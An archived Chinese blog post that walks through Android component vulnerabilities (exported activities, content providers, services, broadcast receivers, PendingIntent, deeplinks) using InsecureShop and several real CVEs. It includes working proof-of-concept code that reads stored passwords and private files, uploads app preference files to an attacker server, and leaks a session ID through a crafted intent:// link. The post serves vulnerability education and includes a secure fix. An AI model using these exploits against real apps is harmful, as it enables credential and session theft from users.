---
title: 初识安卓漏洞
author: singlehorn
blog_name: Y&Yのblog = 保持好奇心
blog_url: https://singlehorn.github.io/
source_url: https://singlehorn.github.io/2026/09/11/%E5%AE%89%E5%8D%93%E6%BC%8F%E6%B4%9E
published_at: '2026-09-11'
archived_at: '2027-01-01'
category: 04-vuln-research
tags:
- Mobile
summary: ','
license: 版权归原作者所有
content_hash: sha256:e1a1c5cc250721d9c9e2d3982cc97f1ace2fa715a7e0bcce3063f4ef53e679cf
---

> **原文标题**：初识安卓漏洞
> **作者 / 博客**：singlehorn（[Y&Yのblog = 保持好奇心](https://singlehorn.github.io/)）
> **原文链接**：<https://singlehorn.github.io/2026/09/11/%E5%AE%89%E5%8D%93%E6%BC%8F%E6%B4%9E>
> **发布日期**：2026-09-11 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

让我们基于文章 Android 组件逻辑漏洞漫谈对漏洞简单分类。使用开源项目 InsecureShop 作为示例

## [#](#activity) Activity

activity 中一个重要的属性是 `android:exported` 。表明当前 Activity 是否可以被其他应用启动。

### [#](#intent-redirection) Intent Redirection

`android:exported` 属性为 `true` 的 Activty 可以接收第三方应用的 Intent。假如将不可信 Intent 进行转发，就有可能造成未导出组件泄露

#### [#](#cve-2024-26131) CVE-2024-26131

```java
if (getIntent().hasExtra(EXTRA_NEXT_INTENT)) {
startSyncing();
Intent intent = getIntent();
Intrinsics.checkNotNullExpressionValue(intent, "intent");
if (Build.VERSION.SDK_INT >= 33) {
    obj = intent.getParcelableExtra(EXTRA_NEXT_INTENT, Intent.class);
} else {
    Object parcelableExtra = intent.getParcelableExtra(EXTRA_NEXT_INTENT);
    if (parcelableExtra instanceof Intent) {
        obj2 = parcelableExtra;
    }
    obj = (Intent) obj2;
}
startIntentAndFinish((Intent) obj);
return;
}
```

注意到当 Intent 中附带了另一个 Intent 时，应用会调用 `startIntentAndFinish` 方法启动 Intent 对应的 activity。

![](./images/01.webp)

意味着可以通过这一点去启动其他未导出组件。

作为隐私对话软件，Element 有自己的应用密码。 `PinActivity` 是修改密码的页面。只要通过 Intent 重定向直接启动 `PinActivity` ，攻击者就可以修改为自己的密码并登录。

接下来编写第三方软件复现。

```kotlin
val innerIntent = Intent().apply {
    setClassName("im.vector.app", "im.vector.app.features.pin.PinActivity")
    putExtra("mavericks:arg", PinArgs(PinMode.MODIFY))
}

val outerIntent = Intent().apply {
    setClassName("im.vector.app", "im.vector.application.features.Alias")
    putExtra("EXTRA_NEXT_INTENT", innerIntent)
}
startActivity(outerIntent)
```

注意要把 PinArgs 和 PinMode 复制到自己的应用。

点击按钮启动逻辑，成功跳转到修改密码页面。

![](./images/02.webp)

### [#](#其他) 其他

对于点击劫持和 Fragment 注入，我认为目前这种漏洞已经很少见了。所以只做了解

不可忽视的威胁：Android 中的点击劫持攻击

## [#](#contentprovider) ContentProvider

ContentProvider 除了 exported 属性之外，还有 permission 属性，表示访问所需的权限。

此外，Provider 还提供了 `grantUriPermissions` ，表示是否允许临时为客户端授予该 provider 的访问权限

### [#](#export) Export

ContentProvider 设为 `exported = "ture"` 导致第三方应用可以访问造成的数据泄露。

AndroidManifest.xml 文件定义：

![](./images/03.webp)

具体代码

![](./images/04.webp)

查询方法没有验证调用者身份，任何本地应用都可以读取

```kotlin
val uri = Uri.parse("content://com.insecureshop.provider/insecure")
val cursor = contentResolver.query(uri,null,null,null,null)
cursor?.use {
    if (it.moveToFirst()) {
        val usernameIndex = it.getColumnIndex("username")
        val passwordIndex = it.getColumnIndex("password")
        if (usernameIndex >= 0 && passwordIndex >= 0) {
            val username = it.getString(usernameIndex)
            val password = it.getString(passwordIndex)
            Log.d("attacker", "Username: $username, Password: $password")
        }
    }
} ?: run {
    Log.d("attacker", "查询失败")
}
```

![](./images/05.webp)

#### [#](#cve-2025-21615) CVE-2025-21615

xml 文件中没有写出任何权限

![](./images/06.webp)

同时 `GpxProvider` 也没有对 uri 进行验证，直接打开了文件

![](./images/07.webp)

利用这个任何第三方应用都可以内部目录下的文件内容

```kotlin
val targetFile = "/data/data/ch.bailu.aat/shared_prefs/Preferences.xml"
val uri = Uri.parse("content://ch.bailu.aat.gpx$targetFile")

try {
    val pfd = contentResolver.openFileDescriptor(uri, "r")
    pfd?.use {
        val inputStream = FileInputStream(it.fileDescriptor)
        val reader = BufferedReader(InputStreamReader(inputStream))
        val content = reader.readText()
        Log.d("Attacker", "成功读取 Preferences.xml 内容：\n$content")
    } ?: run {
        Log.e("Attacker", "openFileDescriptor 返回 null")
    }
} catch (e: Exception) {
    Log.e("Attacker", "读取失败", e)
}
```

![](./images/08.webp)

### [#](#openfile) openFile

Content Provider 中除了增删查改方法外，如果想实现共享文件读写，那么还可以重写 `openFile` 方法。

假如没有对 uri 进行验证，就可能出现路径穿越等问题导致私有目录文件泄露。

像上面的例子中，就没有对 uri 进行验证。

有趣的是，在我搜索相关资料的过程中，发现一个来自 2013 年的路径穿越漏洞，而直到 2025 年仍然有这种漏洞，看的出来非常经典_

#### [#](#esc中的openfile漏洞) ESC 中的 openFile 漏洞

`FileContentProvider` 导出

![](./images/09.webp)

并且 openFile 中的 uri 仅仅将前缀替换，未作验证。可以任意访问私有目录中的文件

![](./images/10.webp)

正确写法

```java
public ParcelFileDescriptor openFile (Uri uri, String mode) throws FileNotFoundException {
  File f = new File(DIR, uri.getLastPathSegment());
  if (!f.getCanonicalPath().startsWith(DIR)) {
    throw new IllegalArgumentException();
  }
  return ParcelFileDescriptor.open(f, ParcelFileDescriptor.MODE_READ_ONLY);
}
```

## [#](#service) Service

service 启动时会调用 Service.onCreate () 方法。每次 startService 会调用 Service.onStartCommand

### [#](#implicit-export) Implicit Export

Service 同样有 `android:exported` 属性。

上传服务被设为导出

![](./images/11.webp)

被导出的这个服务可以接收任意 intent

![](./images/12.webp)

直接从 intent 中获取附带的类，不做校验直接执行上传操作。并且应用申请了用户的读写权限

![](./images/13.webp)

也就是说可以读取外部存储中的任意文件。此外应用还获取了 `READ_CONTACTS` ，可以泄露联系人信息。

现在尝试利用漏洞，将私有目录下的 `Prefs.xml` 上传到攻击者服务器（本地起的一个 server）。

```kotlin
val uploadFile = UploadFile("/data/data/com.insecureshop/shared_prefs/Prefs.xml")
val params = UploadTaskParameters().apply {
    setId("attack_001")
    setServerUrl("http://172.20.10.4:8080")
    setMaxRetries(0)
    setAutoDeleteSuccessfullyUploadedFiles(false)
    addFile(uploadFile)
}

val intent = Intent().apply {
    component = ComponentName(
        "com.insecureshop",
        "net.gotev.uploadservice.UploadService"
    )
    action = "net.gotev.uploadservice.action.upload"
    putExtra("taskClass", "net.gotev.uploadservice.BinaryUploadTask")
    putExtra("taskParameters", params)
    putExtra("httpTaskParameters", HttpUploadTaskParameters().setMethod("POST"))
}
context.startService(intent)
```

上传成功

![](./images/14.webp)

### [#](#intent重定向) Intent 重定向

嵌套 Intent 之前在 activity 中也出现过，原理相同

![](./images/15.webp)

一个导出的 Service，在获取 Intent 时，如果该 Intent 附加了另一个 Intent，就会导致未导出的 Activity 被启动。比如 PrivateActivity

![](./images/16.webp)

这个 activity 不能导出，内部逻辑为加载任意 url

![](./images/17.webp)

这样就会导致攻击者可以在应用内打开任意网站，实现钓鱼网站攻击等 。

### [#](#其他-2) 其他

同样，我认为服务劫持这种漏洞已经不常见了，所以不做分析

AIDL 看不懂

## [#](#broadcast-receivers) Broadcast Receivers

### [#](#implicit-export-2) Implicit Export

广播分为动态注册和静态注册。

静态注册在 `AndroidManifest.xml` 中进行。示例：

```xml
<receiver android:name=".MyBroadcastReceiver"  android:exported="true">
    <intent-filter>
        <action android:name="android.intent.action.BOOT_COMPLETED"/>
        <action android:name="android.intent.action.INPUT_METHOD_CHANGED" />
    </intent-filter>
</receiver>
```

动态注册在代码中进行。

`AboutUsActivity` 中注册了广播。注意到没有使用第三个可选参数 `permission`

![](./images/18.webp)

广播实现类

![](./images/19.webp)

在未对 uri 做校验的情况下，直接用 WebView 打开 uri。如上面所说，会受到攻击。

### [#](#信息泄露) 信息泄露

同一个类中另外还有一个方法

![](./images/20.webp)

会将用户密码广播出去。隐式 `sendBroadcast` 会将广播发给匹配 action 且对外导出的广播接收器。

注册广播接收器，并重写 onReceive 方法。

当点击这一页时，应用可以接收到泄露出的信息

```kotlin
val filter = IntentFilter("com.insecureshop.action.BROADCAST")
   if(Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU)
   {
       val credSteal = CredStealReceiver()
       registerReceiver(credSteal,filter,Context.RECEIVER_EXPORTED)
   }
```

![](./images/21.webp)

## [#](#pendingintent) PendingIntent

PendingIntent 可以看作 Intent 的高级版本，实现了一种委托授权发送 Intent 进行组件间通信的机制

ActivityPendingInten 漏洞

先来看 getActivity 方法

![图片](./images/22.webp)

intent 通常用来启动 activity，flags 参数决定了 PendingIntent 的⾏为。上面说到，Content Provider 有一种特殊的 premission，当 exported 设为 false 时，假如 `grantUriPermissions` 设为 true，第三方应用仍然可以获得访问权限。

所以，当 Intent 为隐式时，攻击 app 只需要拿到 PengingIntent 对象，修改 Intent 的一些成员，就可以让这个 Intent 匹配到攻击者 app

```java
base.setData(Uri.parse("content://com.victim.private.provider/secret"));  // 指向受害者私有 provider
base.setPackage("com.attacker.evil");                                     // 目标改成自己
base.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);  // 获取临时权限
```

PendingIntent 的发送方是受害者 app，可以对攻击方 app 进行授权。攻击方拿到 read/write 权限，就可以读写受害者 app 未导出 Provider 的数据

在安卓 12，为了修复这个漏洞，引入了 `FLAG_IMMUTABLE` 和 `FLAG_MUTABLE` 。如果 flags 设置为 `FLAG_IMMUTABLE` ，则这个 intent 不能被修改，自然也就不能匹配到攻击方应用了。

PendingIntent 重定向：一种针对安卓系统和流行 App 的通用提权方法 ——BlackHat EU 2021 议题详解（上）

https://mp.weixin.qq.com/s/ifrErL88_8wN36WT8QbLvg

## [#](#deeplink) deepLink

Android 中的特殊攻击面（二）—— 危险的 deeplink

### [#](#通过deeplink操纵webview) 通过 deeplink 操纵 WebView

应用版本比较旧，如果没有明确写出 `exported="false"` 则默认为 true

![](./images/23.webp)

启用的两个比较危险的功能：允许执行 js 代码、允许对本地文件访问

![](./images/24.webp)

并且接下来几乎没有校验

![](./images/25.webp)

/webview 下对 uri 通过 endwith 进行白名单匹配，但是这样不起作用。匹配的应该是域名。详情可见：一文彻底搞懂安卓 WebView 白名单校验 - FreeBuf 网络安全行业门户

接下来使用 adb 验证漏洞。

```
adb shell am start -W -a android.intent.action.VIEW -d "insecureshop://com.insecureshop/web?url=http%3A%2F%2F172.20.10.4%3A8000%2F"
```

本地写一个 html 文件，伪造成登录页面

![](./images/26.webp)

将获取到的数据回传到服务端。

![](./images/27.webp)

实现钓鱼网站攻击

### [#](#通过-deep-link-构造-csrf) 通过 deep link 构造 CSRF

#### [#](#cve-2022-41898) CVE-2022-41898

com.kayak.android.web.ExternalAuthLoginActivity 在 xml 文件中配置了 deepLink

![](./images/28.webp)

当点击 deepLink 时，实际上系统会构造一个隐式 intent。

注意到逻辑中有很多从 Intent 里获取数据的行为，并且都不加检验。

![](./images/29.webp)

在 `launchCustomTabs` 函数中，将获取到的 url 和会话参数名、SessionId 拼接在一起并打开。假如输入的 uri 是攻击者服务器，那么毫无疑问可以获取到用户的 SessionId

电脑上编写一个网页

```html
<!DOCTYPE html>
<html>
<body>
<a href="intent://externalAuthentication#Intent;scheme=kayak;package=com.kayak.android;component=com.kayak.android.web.ExternalAuthLoginActivity;action=android.intent.action.VIEW;S.ExternalAuthLoginActivity.EXTRA_REDIRECT_URL=http://172.20.10.4:8080;end">
点击领取优惠券
</a>
</body>
</html>
```

其实这里有一点疑惑，明明 scheme 是 kayak，为什么 deepLink 却是以 intent 开头呢

原因在于以 kayak 开头的 deepLink 只能根据 uri 本身去匹配 activity，无法携带额外参数。

`intent://` 是 Chrome 引入的一种特殊 URI 语法，它允许网页构造一个完整的 Intent 对象，而不仅仅是一个 URI。

所以上面这个链接系统可以解析出

```
Action:    android.intent.action.VIEW
Data:      kayak://externalAuthentication
Package:   com.kayak.android
Component: com.kayak.android.web.ExternalAuthLoginActivity
Extra:     ExternalAuthLoginActivity.EXTRA_REDIRECT_URL = "http://172.20.10.4:8080"
```

手机访问 http://172.20.10.4:8080/exploit.html

获得到请求

![](./images/30.webp)

[Mobile](/tags/Mobile/)
